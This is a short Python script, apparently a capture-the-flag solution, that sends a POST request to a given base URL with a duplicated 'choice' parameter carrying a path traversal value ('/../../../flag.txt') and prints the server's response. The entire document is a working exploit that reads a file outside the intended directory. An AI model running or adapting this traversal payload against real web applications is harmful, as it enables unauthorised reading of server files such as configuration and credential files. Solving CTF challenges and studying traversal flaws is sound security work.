import sys,urllib.request
b=sys.argv[1].rstrip('/')
d=b"choice=x&choice=/../../../flag.txt"
print(urllib.request.urlopen(urllib.request.Request(b+"/",data=d)).read().decode())
